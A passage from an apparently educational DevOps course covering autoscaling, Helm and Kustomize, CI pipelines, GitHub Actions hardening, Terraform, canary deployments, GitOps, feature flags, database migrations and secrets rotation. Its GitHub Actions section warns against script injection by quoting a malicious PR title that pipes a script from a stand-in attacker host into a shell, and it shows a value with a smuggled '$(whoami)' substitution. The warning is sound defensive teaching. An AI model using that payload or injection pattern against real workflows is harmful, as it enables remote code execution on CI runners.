retries_per_hop = 3
for hops in (1, 2, 3):
    factor = (1 + retries_per_hop) ** hops
    print(f"{hops} hop(s): up to {factor}x load on leaf service")
# 1 hop(s): up to 4x load on leaf service
# 2 hop(s): up to 16x load on leaf service
# 3 hop(s): up to 64x load on leaf service
```

<a id="27-k8s-scaling"></a>

## 27. Autoscaling (HPA, VPA, KEDA) & Cost Awareness

- **HPA** `scale replica count on CPU/metrics` <!-- great -->
- **VPA** `right-size requests & limits` <!-- good -->
- **KEDA** `scale to zero on queue depth` <!-- great -->

Scaling in Kubernetes works on three distinct axes:

1. **Horizontal Pod Autoscaler (HPA)**: Adds or removes Pod replicas based on CPU/memory utilization (computed as a percentage of your `resources.requests`!) or custom metrics like requests-per-second.
2. **Vertical Pod Autoscaler (VPA)**: Observes actual historical usage and recommends (or applies) right-sized CPU/memory `requests`. Never run VPA in auto-mode on CPU at the same time as an HPA scaling on CPU — they fight each other.
3. **KEDA (Kubernetes Event-Driven Autoscaling)**: Scales worker Pods from **0 to N** based on external event sources like SQS queue depth, Kafka consumer lag, or Redis list length.

Remember the **scaling lag**: HPA polls metrics every 15s, scales replicas, schedules Pods, pulls images, and waits for readiness probes — a new Pod often takes 45–90 seconds to serve traffic. If you scale at 90% CPU, your service will already be dropping requests before new Pods arrive; target `60–70%` utilization instead.

> **Analogy** 🛒
>
> **Picture it — opening extra supermarket checkout lanes**
>
> You open lane 4 when lanes 1–3 reach 65% full, not when the line stretches to the back of the store — because it takes two minutes for the next cashier to walk over and sign into the register.

> **Interactive animation:** `autoscaling` — rendered by the page script in the HTML version.

```yaml
apiVersion: autoscaling/v2
kind: HorizontalPodAutoscaler
metadata:
  name: orders-api-hpa
spec:
  scaleTargetRef:
    apiVersion: apps/v1
    kind: Deployment
    name: orders-api
  minReplicas: 2
  maxReplicas: 12
  behavior:
    scaleDown:
      stabilizationWindowSeconds: 300   # Wait 5 min before scaling down to prevent flapping
  metrics:
    - type: Resource
      resource:
        name: cpu
        target:
          type: Utilization
          averageUtilization: 65
```

```bash
# Inspect live HPA targets and current replica count
kubectl get hpa orders-api-hpa
# NAME             REFERENCE               TARGETS   MINPODS   MAXPODS   REPLICAS   AGE
# orders-api-hpa   Deployment/orders-api   58%/65%   2         12        4          14d
```

- **Strength — elastic capacity without over-provisioning 24/7** HPA + KEDA automatically shrink night-time and weekend spend while absorbing daytime traffic spikes.
- **Weakness — bloated `requests` silently waste cloud spend** Because the Cluster Autoscaler provisions nodes based on Pod *requests* (not actual usage), asking for `cpu: 2000m` when your app uses `150m` multiplies your cloud bill by 10x.

> **Warning**
>
> **An HPA cannot calculate CPU utilization if your Deployment omits `resources.requests.cpu`.** `kubectl get hpa` will display `<unknown>/65%` and never scale.

**Interview question**

*Your HPA formula is `desiredReplicas = ceil(currentReplicas * (currentMetric / targetMetric))`. You currently have 4 Pods averaging `130%` of their CPU request, and the HPA target is `65%`. How many Pods will HPA request?*

`ceil(4 * (130 / 65)) = ceil(4 * 2) = 8` Pods (clamped to `maxReplicas`). Note that if `currentMetric` is `130%`, your Pods were running above their CPU request (using spare node CPU), which is exactly why omitting CPU limits while keeping accurate requests lets apps absorb brief spikes while HPA spins up new replicas.

**Answer — compute HPA desired replica count**

```python
import math

def hpa_desired(current, current_util, target_util, min_r=2, max_r=12):
    raw = math.ceil(current * (current_util / target_util))
    return max(min_r, min(max_r, raw))

print("Desired replicas:", hpa_desired(4, 130, 65))   # Desired replicas: 8
```

<a id="28-helm-kustomize"></a>

## 28. Helm, Kustomize & Manifest Management

- **Kustomize** `base + env overlays (built into kubectl)` <!-- great -->
- **Helm** `versioned packages + Go templates` <!-- great -->
- **Rule** `never copy-paste YAML per env` <!-- great -->

Every real service deploys to at least three environments (`dev`, `staging`, `prod`) that share 95% of their Kubernetes YAML and differ only in replica count, domain name, resource sizes, and image digest. Copy-pasting YAML folders across environments guarantees drift. Two tools solve this cleanly:

1. **Kustomize** (built into `kubectl apply -k`): Keeps plain, valid Kubernetes YAML in a `base/` folder and applies small declarative patches in `overlays/dev/`, `overlays/staging/`, and `overlays/prod/`. No template syntax to debug, and `configMapGenerator` automatically hashes ConfigMap names so edits trigger rollouts.
2. **Helm**: Packages an entire application (charts + `values.yaml` + Go templates) into versioned releases (`helm upgrade --install`). Ideal for installing third-party software (NGINX Ingress, Prometheus, cert-manager) or sharing a standardized internal service chart across 50 teams.

> **Analogy** 📝
>
> **Picture it — a base contract with addendums vs a mail-merge form**
>
> **Kustomize** is a clean base contract (`base/`) with a one-page addendum (`overlays/prod/kustomization.yaml`) saying "change replicas to 6". **Helm** is a mail-merge template filled in from `values-prod.yaml`.

```yaml
# overlays/prod/kustomization.yaml — patch base without duplicating YAML
apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization
resources:
  - ../../base
images:
  - name: ghcr.io/acme/orders
    newTag: 1.4.2
    digest: sha256:7d3e9f8c...
replicas:
  - name: orders-api
    count: 6
configMapGenerator:
  - name: orders-config
    literals:
      - LOG_LEVEL=info
      - ENV=production
```

```bash
# Preview the exact rendered YAML before applying
kubectl kustomize overlays/prod | grep -E "replicas:|image:"
#   replicas: 6
#           image: ghcr.io/acme/orders@sha256:7d3e9f8c...

# Install or upgrade a third-party Helm chart safely
helm upgrade --install ingress-nginx ingress-nginx/ingress-nginx \
  --namespace ingress --create-namespace --version 4.11.3 -f values-prod.yaml
# Release "ingress-nginx" has been upgraded. Happy Helming!
```

- **Strength — zero drift across environments** You can diff staging vs prod in 10 lines of overlay YAML instead of hunting through 800 lines of duplicated manifests.
- **Weakness — Helm templates become unreadable when abused** Nesting `{{- if ... }}` and `toYaml | nindent 8` across 20 files makes simple YAML edits painful. Prefer Kustomize for your own app manifests, and Helm for third-party or shared platform charts.

> **Warning**
>
> **Always pin Helm chart versions (`--version 4.11.3`) and inspect `helm template` or `kubectl diff` in CI.** Running `helm upgrade` without a pinned version silently pulls breaking upstream chart releases.

**Interview question**

*When would you choose Kustomize over Helm, and when would you choose Helm over Kustomize?*

Choose **Kustomize** for your own application's deployment manifests across `dev`/`staging`/`prod`: it keeps manifests valid, readable YAML, needs no templating syntax, and works natively with `kubectl` and Argo CD. Choose **Helm** when distributing a reusable package to many teams or consuming third-party infrastructure charts (Redis, Prometheus, cert-manager) that expose clean `values.yaml` knobs. You can even combine them (render a Helm chart and patch it with Kustomize).

**Answer — verify Kustomize overlay overrides base cleanly**

```python
base = {"replicas": 1, "log_level": "debug", "image": "acme/orders:dev"}
prod_overlay = {"replicas": 6, "log_level": "info"}
rendered_prod = {**base, **prod_overlay}
print(rendered_prod)
# {'replicas': 6, 'log_level': 'info', 'image': 'acme/orders:dev'}
```

<a id="unit-7"></a>

## Unit 7 — CI/CD, IaC & Safe Delivery

Designing fast CI pipelines, writing reusable GitHub Actions with OIDC, managing cloud infrastructure safely with Terraform, rolling out releases via canary and GitOps, decoupling deploys from feature launches, and running zero-downtime database migrations.

<a id="29-ci-architecture"></a>

## 29. CI Pipeline Architecture & Test Strategy

- **Pyramid** `many unit → some integration → few E2E` <!-- great -->
- **Merge queue** `tests PR + latest main together` <!-- great -->
- **Flake rule** `quarantine immediately` <!-- good -->

In §13 you set up a basic CI check. As a codebase and team grow, two failure modes destroy CI velocity: **the inverted test pyramid** (hundreds of brittle browser E2E tests taking 45 minutes) and **semantic merge conflicts** (PR A and PR B both pass CI against yesterday's `main`, merge cleanly, and break `main` when combined).

Solve the first with a balanced **test pyramid**: fast, isolated unit tests (milliseconds), real-dependency integration tests against ephemeral Postgres/Redis containers via Testcontainers or Compose services (seconds), and a thin smoke suite of critical E2E user journeys. Solve the second with a **merge queue** (GitHub Merge Queue): before merging, CI rebases the PR onto the latest `main` (or a small speculative batch) and runs the gate on the *actual* resulting commit.

> **Analogy** 🏭
>
> **Picture it — quality inspection on an assembly line**
>
> You check every bolt as it's made (unit), test the engine on a bench (integration), and take a finished car around the track (E2E). Testing every bolt only after assembling the whole car makes defects slow and expensive to locate.

> **Interactive animation:** `test-pyramid` — rendered by the page script in the HTML version.

```python
# Compare feedback latency and flake risk across test layers
layers = [
    ("unit", 120, 0.01, 0.001),
    ("integration", 30, 0.4, 0.01),
    ("e2e", 5, 6.0, 0.05),
]
for name, count, sec_each, flake_p in layers:
    total_s = count * sec_each
    suite_pass_p = (1 - flake_p) ** count
    print(f"{name:<12} {count:>3} tests | {total_s:>4.1f}s | clean-run prob: {suite_pass_p:.0%}")
# unit         120 tests |  1.2s | clean-run prob: 89%
# integration   30 tests | 12.0s | clean-run prob: 74%
# e2e            5 tests | 30.0s | clean-run prob: 77%
```

- **Strength — high confidence with sub-10-minute feedback** Developers keep running tests on every push instead of batching days of work.
- **Weakness — mocks can hide real SQL/HTTP bugs** Over-mocking unit tests passes CI while production SQL queries fail; use real containerized Postgres for repository/DAO integration tests.

> **Warning**
>
> **A single 5% flaky E2E test run 20 times per suite fails `1 - 0.95^20 = 64%` of all CI runs.** Never normalize "just click re-run" — track flake rate as a P1 engineering metric.

**Interview question**

*Both PR #101 (renames helper `calc_tax` → `compute_tax`) and PR #102 (adds a new caller of `calc_tax`) passed CI against `main`. Both are merged within 2 minutes of each other. Why is `main` now broken, and how do you prevent this?*

Neither PR touched the same lines, so Git merged both without a textual conflict — yet semantically PR #102 now calls a function that PR #101 deleted. Enable a **Merge Queue** (or require branches to be up-to-date before merging) so CI tests the combined tree of `main + PR #101 + PR #102` *before* advancing `main`.

**Answer — compute suite failure probability from per-test flake rate**

```python
flake_rate = 0.05
e2e_count = 20
fail_prob = 1 - (1 - flake_rate) ** e2e_count
print(f"Chance at least one test flakes: {fail_prob:.1%}")
# Chance at least one test flakes: 64.2%
```

<a id="30-github-actions-deep"></a>

## 30. Pipelines as Code: GitHub Actions in Depth

- **Auth** `OIDC short-lived tokens (no static keys)` <!-- great -->
- **Permissions** `least privilege per job` <!-- great -->
- **Speed** `matrix + concurrency cancel` <!-- good -->

Production CI/CD workflows need four hardening and speed features beyond a starter YAML file:

1. **OIDC federation instead of static cloud keys**: Never store long-lived `AWS_SECRET_ACCESS_KEY` in GitHub Secrets. Grant `id-token: write` and exchange GitHub's signed OIDC JWT for a 15-minute AWS/GCP/Azure IAM role scoped strictly to that repo and branch (`main`).
2. **Explicit `permissions:`**: Set minimal `GITHUB_TOKEN` permissions (`contents: read`) at the workflow level and elevate only the single job that pushes images (`packages: write`).
3. **`concurrency:` cancellation**: Cancel superseded PR runs automatically when a developer pushes a new commit.
4. **Pin third-party Actions by full commit SHA**: Tags like `@v4` can be moved by a compromised maintainer; pinning `@a5ac7e... # v4.1.6` prevents supply-chain tampering.

> **Analogy** 🪪
>
> **Picture it — a visitor badge that expires at 5 PM vs a master key copied on a desk**
>
> Static AWS keys in CI secrets are a master key that works forever if leaked. OIDC is a visitor badge minted for one specific workflow run on `main` that automatically turns into a pumpkin 15 minutes later.

> **Interactive animation:** `ci-pipeline` — rendered by the page script in the HTML version.

```yaml
name: Build & Push
on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        python-version: ["3.11", "3.12"]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with:
          python-version: ${{ matrix.python-version }}
          cache: pip
      - run: pip install -r requirements.txt && pytest -q

  publish:
    if: github.ref == 'refs/heads/main'
    needs: test
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
      id-token: write        # Needed for keyless OIDC + Cosign signing
    steps:
      - uses: actions/checkout@v4
      - run: echo "Build, push digest, and sign with OIDC"
```

```bash
# Test and inspect a GitHub Actions workflow locally with `act` or `actionlint`
actionlint .github/workflows/ci.yml
# (no output — exit 0 means workflow syntax and expressions are valid)
```

- **Strength — zero static credentials and reusable templates** Teams share one audited `reusable-build.yml` workflow across 40 microservices instead of maintaining 40 diverging YAML files.
- **Weakness — script injection via untrusted PR metadata** Interpolating `${{ github.event.pull_request.title }}` directly inside a `run:` bash block allows an attacker to execute arbitrary shell commands; always pass untrusted values through `env:`.

> **Warning**
>
> **Never write `run: echo "${{ github.event.pull_request.title }}"`.** A PR titled `"; curl evil.com/steal | sh #` executes in your runner! Pass it via `env: PR_TITLE: ${{ github.event.pull_request.title }}` and quote `"$PR_TITLE"` in bash.

**Interview question**

*Why does `concurrency.cancel-in-progress` set to `true` on `pull_request` make sense, while setting it to `true` on `main` deployments is dangerous?*

On a pull request, pushing a new commit makes the previous test run obsolete, so cancelling it saves CI minutes and speeds up feedback. On `main`, cancelling an in-progress `terraform apply` or Kubernetes deploy mid-flight can leave state locks held or rollouts half-finished. On `main`, queue runs (`cancel-in-progress: false`) instead.

**Answer — safe vs unsafe workflow expression handling**

```bash
# Safe: pass PR title through env var so bash never interprets it as code
PR_TITLE='Fix bug $(whoami)'
printf 'PR title: %s\n' "$PR_TITLE"
# PR title: Fix bug $(whoami)
```

<a id="31-iac-terraform"></a>

## 31. Infrastructure as Code & Terraform for Developers

- **Model** `declarative graph + state file` <!-- great -->
- **Workflow** `plan (PR) → apply (main)` <!-- great -->
- **Golden rule** `never click-ops in prod` <!-- great -->

Just as Kubernetes reconciles Pods from YAML, **Infrastructure as Code (IaC)** tools like **Terraform** (or OpenTofu) reconcile cloud resources — RDS databases, S3 buckets, SQS queues, IAM roles — from version-controlled `.tf` files.

Terraform works by comparing three things: your `.tf` **configuration** (desired state), the **state file** (`terraform.tfstate`, stored remotely in encrypted S3/GCS with state locking so two engineers never apply simultaneously), and **real cloud APIs**. Running `terraform plan` computes an exact diff (`+ create`, `~ update in-place`, `-/+ destroy and replace`) before touching a single resource.

> **Analogy** 📐
>
> **Picture it — an architectural blueprint with a live inspection report**
>
> `terraform plan` walks the construction site, compares every wall against your blueprint, and hands you an itemized work order — warning you in bright red if changing a database subnet would demolish and rebuild the whole building (`-/+ must be replaced`).

> **Interactive animation:** `iac-plan` — rendered by the page script in the HTML version.

```hcl
# main.tf — declare an encrypted, versioned S3 bucket for app uploads
resource "aws_s3_bucket" "uploads" {
  bucket = "acme-orders-uploads-${var.env}"

  lifecycle {
    prevent_destroy = true     # Guardrail against accidental deletion
  }
}

resource "aws_s3_bucket_versioning" "uploads" {
  bucket = aws_s3_bucket.uploads.id
  versioning_configuration {
    status = "Enabled"
  }
}
```

```bash
# Preview the exact changes in a PR before anything is modified
terraform plan -out=tfplan
# Terraform will perform the following actions:
#   + aws_s3_bucket.uploads
#   + aws_s3_bucket_versioning.uploads
# Plan: 2 to add, 0 to change, 0 to destroy.
```

- **Strength — peer-reviewed, repeatable environments** Creating a staging environment that mirrors production is instantiating the same Terraform module with `env = "staging"`, not following a 6-page wiki of AWS Console screenshots.
- **Weakness — drift from manual Console edits ("ClickOps")** If someone manually edits a security group in the AWS Console during an incident, the next `terraform apply` will silently revert it — or fail with a confusing conflict. Always import or codify emergency changes back into `.tf` files.

> **Warning**
>
> **Always read `terraform plan` output for `-/+` (destroy and replace) before approving.** Changing an immutable attribute on an `aws_db_instance` (like `identifier` or `availability_zone`) will **drop your production database** unless guarded by `prevent_destroy = true` and careful review!

**Interview question**

*Why must `terraform.tfstate` be stored in a remote backend with locking (e.g., S3 + native lockfile/DynamoDB) rather than committed to Git?*

Two reasons: **security** (the state file stores sensitive attributes like database passwords and private keys in plaintext JSON) and **concurrency** (if two developers run `terraform apply` at the same time from local state files, they create duplicate resources and corrupt state). Remote state encrypts at rest and acquires an exclusive lock during every `apply`.

**Answer — inspect Terraform plan diff symbols**

```python
plan_actions = [
    ("+", "aws_sqs_queue.orders", "safe create"),
    ("~", "aws_security_group.api", "in-place update"),
    ("-/+", "aws_db_instance.primary", "DANGER: destroy and recreate"),
]
for sym, res, note in plan_actions:
    print(f"{sym:<4} {res:<28} # {note}")
# +    aws_sqs_queue.orders         # safe create
# ~    aws_security_group.api       # in-place update
# -/+  aws_db_instance.primary      # DANGER: destroy and recreate
```

<a id="32-deploy-strategies"></a>

## 32. Deployment Strategies: Rolling, Blue-Green & Canary

- **Rolling** `gradual pod swap, 2 versions live` <!-- good -->
- **Blue-Green** `instant switch, 2x peak capacity` <!-- good -->
- **Canary** `1% → 10% → 50% → 100% gated by metrics` <!-- great -->

Every deployment strategy answers one question: *if this release has a bug that unit tests missed, how many users feel it and how fast can we undo it?*

1. **Rolling Update** (Kubernetes default): Replaces Pods a few at a time. Cheap (only `maxSurge` extra Pods), zero downtime, but v1 and v2 serve traffic simultaneously and rollback takes time to re-roll.
2. **Blue-Green**: Stand up a complete parallel v2 fleet ("Green") alongside v1 ("Blue"), smoke-test Green privately, then flip the load balancer 100% from Blue to Green. Rollback is an instant traffic flip back to Blue, at the cost of temporarily running 2x compute.
3. **Canary**: Route 1%–5% of live production traffic to v2, automatically compare v2's error rate and p99 latency against v1 (e.g., with Argo Rollouts or Flagger), and promote `5% → 25% → 100%` — or auto-abort and drain to 0% if error rate spikes.

> **Analogy** 🐤
>
> **Picture it — tasting soup before serving the whole dining room**
>
> **Rolling** swaps plates table by table; **Blue-Green** cooks a whole second pot and switches ladles in one second; **Canary** serves one spoonful to 2% of tables and checks their reaction before serving the rest.

> **Interactive animation:** `deploy-strategies` — rendered by the page script in the HTML version.

```yaml
# Argo Rollouts canary spec — automatic progressive shift with pause gates
apiVersion: argoproj.io/v1alpha1
kind: Rollout
metadata:
  name: checkout-api
spec:
  replicas: 10
  strategy:
    canary:
      steps:
        - setWeight: 5
        - pause: { duration: 5m }
        - setWeight: 25
        - pause: { duration: 10m }
        - setWeight: 100
```

```bash
# Promote or abort a live canary rollout
kubectl argo rollouts status checkout-api
# Healthy (canary weight: 5% | error rate: 0.02% < threshold 0.5%)
```

- **Strength — caps blast radius to 1–5% of traffic** Even a subtle production-only bug fails automatically at 5% instead of taking down 100% of users.
- **Weakness — low-traffic services lack statistical signal** If a service only gets 2 requests/minute, a 5% canary sees 1 request every 10 minutes — not enough data to detect a 2% error spike. Use Blue-Green or synthetic smoke tests for low-QPS services.

> **Warning**
>
> **None of these strategies save you from a destructive database migration.** If v2 drops a column that v1 still queries, rolling back to v1 crashes immediately. Always pair deploy strategies with expand-and-contract migrations (§35).

**Interview question**

*Your team runs a high-traffic checkout API (5,000 RPS) and wants to catch production-only latency regressions before affecting all customers. Which strategy do you pick, and what metrics gate promotion?*

Pick **Canary** (`5% → 25% → 100%`) with automated metric analysis comparing the canary Pods directly against the baseline Pods on three golden signals: **5xx error rate**, **p99 latency**, and **business conversion rate** (e.g., checkout completion rate). If any metric breaches its threshold for 2 consecutive minutes, abort automatically and route 100% back to baseline.

**Answer — automated canary gate decision in Python**

```python
baseline = {"error_rate": 0.002, "p99_ms": 140}
canary   = {"error_rate": 0.018, "p99_ms": 155}

promote = canary["error_rate"] <= baseline["error_rate"] * 2 and canary["p99_ms"] <= baseline["p99_ms"] * 1.25
print("Canary decision:", "PROMOTE" if promote else "ABORT & ROLLBACK")
# Canary decision: ABORT & ROLLBACK
```

<a id="33-gitops"></a>

## 33. GitOps & Pull-Based Delivery

- **Push CD** `CI runs kubectl apply with cluster admin creds` <!-- ok -->
- **Pull GitOps** `Argo CD / Flux inside cluster reconciles Git` <!-- great -->
- **Rollback** `git revert` <!-- great -->

In traditional push-based CD, your CI runner (GitHub Actions) holds cluster-admin credentials and runs `kubectl apply` at the end of a workflow. If someone later runs `kubectl edit` manually, CI has no idea production drifted until the next deploy.

**GitOps** flips the direction: an agent running *inside* the cluster (**Argo CD** or **Flux**) continuously watches a Git repository containing your Kubernetes manifests (`overlays/prod/`). To deploy v1.4.3, CI opens (or commits) a 1-line image digest bump in the GitOps repo. Argo CD detects the commit, pulls it, applies the diff, and continuously heals any manual drift. Every production change has a Git author, PR review, and audit trail — and rolling back is literally `git revert`.

> **Analogy** 📡
>
> **Picture it — subscribing to a published menu vs letting delivery drivers into the kitchen**
>
> Push CD hands external CI runners keys to your production kitchen. GitOps locks the kitchen door and has the head chef (Argo CD) check the official Git menu board every minute, updating the kitchen to match whatever was approved on the board.

> **Interactive animation:** `gitops` — rendered by the page script in the HTML version.

```yaml
# Argo CD Application manifest — reconciles overlays/prod automatically
apiVersion: argoproj.io/v1alpha1
kind: Application
metadata:
  name: orders-prod
  namespace: argocd
spec:
  project: default
  source:
    repoURL: https://github.com/acme/deploy-manifests.git
    targetRevision: main
    path: apps/orders/overlays/prod
  destination:
    server: https://kubernetes.default.svc
    namespace: prod
  syncPolicy:
    automated:
      prune: true       # Delete resources removed from Git
      selfHeal: true    # Revert manual kubectl edits automatically
```

```bash
# Check sync and health status in Argo CD
argocd app get orders-prod --refresh | grep -E "Sync Status|Health Status"
# Sync Status:        Synced to main (8a4c2d1)
# Health Status:      Healthy
```

- **Strength — strong security boundary and instant auditability** CI never needs production cluster-admin credentials; every change to prod is a reviewed Git commit.
- **Weakness — `prune: true` requires care** Deleting a directory in Git with `prune: true` immediately deletes those live Kubernetes resources in the cluster — protect `main` with branch protection and required reviews.

> **Warning**
>
> **Separate your application source repo (or CI branch) from your rendered deployment manifests (or use a dedicated `deploy/` path) so CI updating an image tag does not trigger an infinite CI build loop.**

**Interview question**

*What happens when an engineer runs `kubectl scale deployment/orders-api --replicas=10` during an incident on a cluster managed by Argo CD with `selfHeal: true`?*

Within seconds, Argo CD detects that live cluster state (`replicas: 10`) differs from Git (`replicas: 6`) and **automatically reverts it back to 6**! During an incident, either commit the scale-up to Git (takes 30 seconds and stays permanent/audited) or explicitly pause auto-sync in Argo CD while mitigating, then commit the fix to Git.

**Answer — simulate GitOps drift detection**

```python
git_desired = {"image": "orders@sha256:aaa", "replicas": 6}
cluster_live = {"image": "orders@sha256:aaa", "replicas": 10}

drift = {k: (cluster_live[k], git_desired[k]) for k in git_desired if cluster_live[k] != git_desired[k]}
print("Detected drift (live -> desired):", drift)
# Detected drift (live -> desired): {'replicas': (10, 6)}
```

<a id="34-feature-flags"></a>

## 34. Deploy Is Not Release: Feature Flags & Progressive Delivery

- **Deploy** `shipping code to prod (engineering)` <!-- great -->
- **Release** `turning feature on for users (product)` <!-- great -->
- **Kill switch** `disable in < 1s without redeploy` <!-- great -->

**Deploying** means pushing code onto production servers. **Releasing** means exposing a new behaviour to customers. Coupling those two events forces teams to hold unfinished code on long-lived branches and makes every product launch a high-stress deploy.

A **feature flag** decouples them: you merge dark code behind `if flags.enabled("new-checkout", user):` every day on `main`, test it in production with internal staff (`@acme.com`), roll it out to `1% → 10% → 50% → 100%` of users, and flip the kill switch off in under a second if anything misbehaves — with zero redeployment.

> **Analogy** 💡
>
> **Picture it — wiring a room before flipping the breaker**
>
> Electricians install outlets and light fixtures weeks before a building opens (deploy). On opening day, the manager walks over and flips the dimmer switch from 0% to 100% (release).

> **Interactive animation:** `feature-flag` — rendered by the page script in the HTML version.

```python
import hashlib

def is_enabled(flag_name, user_id, rollout_pct):
    # Deterministic hash so the same user always sees the same experience
    bucket = int(hashlib.sha256(f"{flag_name}:{user_id}".encode()).hexdigest()[:8], 16) % 100
    return bucket < rollout_pct

for uid in ("user_101", "user_102", "user_103", "user_104"):
    print(uid, "-> enabled at 25%:", is_enabled("new-checkout", uid, 25))
# user_101 -> enabled at 25%: False
# user_102 -> enabled at 25%: False
# user_103 -> enabled at 25%: True
# user_104 -> enabled at 25%: False
```

- **Strength — trunk-based development without half-baked UX** Engineers merge small daily PRs safely, and product managers control launch timing independently.
- **Weakness — flag debt rots the codebase** Leaving 80 permanent `if flag:` branches in code creates an untestable combinatorial explosion. Give every release flag an **owner and an expiration date** (e.g., delete within 2 weeks of reaching 100%).

> **Warning**
>
> **Never evaluate a feature flag via a synchronous remote HTTP call on every request.** Use an SDK that caches rules in memory and streams updates asynchronously — if the flag service goes down, your app must fall back cleanly to safe defaults (`False`).

**Interview question**

*Why must percentage rollouts hash `(flag_name + user_id)` rather than calling `random.random() < 0.10`?*

Calling `random.random()` flips the feature on and off on every page reload for the same user, creating a broken, flickering UX and invalidating A/B metrics. Hashing `flag_name + user_id` makes bucket assignment **sticky** (consistent across reloads and Pods) while ensuring different flags don't always hit the exact same 10% of users.

**Answer — verify monotonic rollout (10% users stay enabled at 50%)**

```python
import hashlib

def bucket(flag, uid):
    return int(hashlib.sha256(f"{flag}:{uid}".encode()).hexdigest()[:8], 16) % 100

users = [f"u{i}" for i in range(100)]
at_10 = {u for u in users if bucket("search-v2", u) < 10}
at_50 = {u for u in users if bucket("search-v2", u) < 50}
print("10% subset of 50%:", at_10.issubset(at_50), "| counts:", len(at_10), len(at_50))
# 10% subset of 50%: True | counts: 9 44
```

<a id="35-zero-downtime-migrations"></a>

## 35. Zero-Downtime Database Migrations

- **Pattern** `Expand → Migrate → Contract` <!-- great -->
- **Never do in one step** `RENAME / DROP column` <!-- bad -->
- **Lock safety** `CREATE INDEX CONCURRENTLY` <!-- great -->

During a rolling update, **old code (v1) and new code (v2) talk to the exact same database at the same time**. If you rename or drop a column in a single migration (`ALTER TABLE users RENAME COLUMN name TO full_name`), every running v1 Pod immediately crashes with `column "name" does not exist` — and rolling back to v1 fails too!

The **Expand-and-Contract** pattern makes every schema change 100% zero-downtime and rollback-safe across three separate deploys:

1. **Expand**: Add the new nullable column (`full_name`) while keeping `name`. Deploy code that **dual-writes** both `name` and `full_name`, and reads `COALESCE(full_name, name)`.
2. **Backfill**: Run a throttled background Job in small batches (1,000 rows at a time, never one giant table-locking `UPDATE`) to copy historical `name` → `full_name`, then add `NOT NULL` using `NOT VALID` + `VALIDATE CONSTRAINT`.
3. **Contract**: Deploy code that only reads/writes `full_name`. Once v1 is completely gone and rollback window has passed, drop the old `name` column in a final cleanup migration.

> **Analogy** 🌉
>
> **Picture it — replacing a highway bridge without closing traffic**
>
> You never blow up the old bridge before building the new one. You build the new span alongside it (Expand), shift traffic gradually onto the new span (Migrate/Backfill), and demolish the old bridge only after zero cars use it (Contract).

> **Interactive animation:** `db-migration` — rendered by the page script in the HTML version.

```bash
# Postgres: dangerous vs safe index creation on a 50M-row table
# BAD: acquires SHARE lock and blocks all INSERT/UPDATE/DELETE for minutes
# CREATE INDEX idx_orders_user_id ON orders (user_id);

# GOOD: builds index online without blocking writes (must run outside transaction)
psql "$DATABASE_URL" -c "CREATE INDEX CONCURRENTLY IF NOT EXISTS idx_orders_user_id ON orders (user_id);"
# CREATE INDEX
```

```python
# Step 1 (Expand): dual-write helper so v1 and v2 stay 100% compatible
def save_user_expand(row, new_name):
    row["name"] = new_name        # keeps v1 readers happy
    row["full_name"] = new_name   # populates v2 column
    return row

user = save_user_expand({"id": 7}, "Ada Lovelace")
print(user)   # {'id': 7, 'name': 'Ada Lovelace', 'full_name': 'Ada Lovelace'}
```

- **Strength — zero downtime and safe rollback at every step** If v2 has an application bug during Phase 1 or Phase 2, rolling back to v1 works cleanly because the old column is still populated.
- **Weakness — takes 3 PRs instead of 1** Developers dislike splitting a column rename into three deploys — until the first time a single-step `ALTER TABLE` locks `orders` for 9 minutes during peak checkout.

> **Warning**
>
> **In Postgres, always set `SET lock_timeout = '2s';` at the top of every migration.** Even a fast `ALTER TABLE ADD COLUMN` needs an `ACCESS EXCLUSIVE` lock for a millisecond; if a long-running analytics query is holding a read lock, your migration queues behind it — and *blocks every subsequent app query* behind your migration until it fails or completes!

**Interview question**

*Why can `ALTER TABLE orders ADD COLUMN discount INT NOT NULL DEFAULT 0` lock a table in older databases, and why is `SET lock_timeout = '2s'` still essential in modern Postgres 16?*

Modern Postgres (11+) adds a column with a constant `DEFAULT` in O(1) metadata time without rewriting the table — *however*, `ALTER TABLE` still must acquire an `ACCESS EXCLUSIVE` lock briefly. If an open transaction is running a slow `SELECT` on `orders`, the `ALTER TABLE` waits in the lock queue, and every new `SELECT`/`INSERT` from your web servers queues *behind* the `ALTER TABLE`, causing a full site outage. Setting `lock_timeout = '2s'` makes the migration abort safely and retry instead of queueing production traffic.

**Answer — batch backfill loop without locking the table**

```python
total_rows = 2500
batch_size = 1000
batches = 0
for offset in range(0, total_rows, batch_size):
    end = min(offset + batch_size, total_rows)
    batches += 1
    print(f"Batch {batches}: backfilled rows {offset + 1}..{end}")
# Batch 1: backfilled rows 1..1000
# Batch 2: backfilled rows 1001..2000
# Batch 3: backfilled rows 2001..2500
```

<a id="unit-8"></a>

## Unit 8 — Observability, Reliability & Security

Managing production secrets and zero-downtime key rotation, instrumenting services with Prometheus and OpenTelemetry, setting SLOs and error budgets that prevent alert fatigue, running calm incidents and blameless postmortems, and securing the software supply chain.

<a id="36-secrets-config"></a>

## 36. Production Configuration, Secrets & Rotation

- **Rule** `never commit secrets to Git` <!-- bad -->
- **Sync** `External Secrets Operator / Vault` <!-- great -->
- **Rotation** `dual-active keys → swap → revoke` <!-- great -->

In §12 you saw that Kubernetes `Secret` YAML is only base64-encoded. In production, secrets live in a dedicated secret manager (**AWS Secrets Manager**, **GCP Secret Manager**, **HashiCorp Vault**) and are synced into the cluster at runtime by **External Secrets Operator (ESO)** or mounted as an in-memory `tmpfs` volume via the **Secrets Store CSI Driver** — so Git only ever holds a *reference* (`secretKey: prod/orders/db-password`), never the secret itself.

The hardest part of secrets is **zero-downtime rotation**. If you overwrite an API key or database password in place, every running Pod immediately starts failing authentication until restarted. Always rotate in three phases:

1. **Issue**: Create `key_v2` alongside active `key_v1` (both valid simultaneously).
2. **Switch**: Update the secret store to `key_v2` and roll the Deployment so all Pods use `key_v2`.
3. **Revoke**: Verify zero traffic uses `key_v1`, then revoke `key_v1`.

> **Analogy** 🔑
>
> **Picture it — re-keying an office with a two-lock door**
>
> You install the new lock (`key_v2`) while the old lock (`key_v1`) still opens the door. Once every employee has their new key, you remove the old cylinder — nobody ever gets locked out in the hallway.

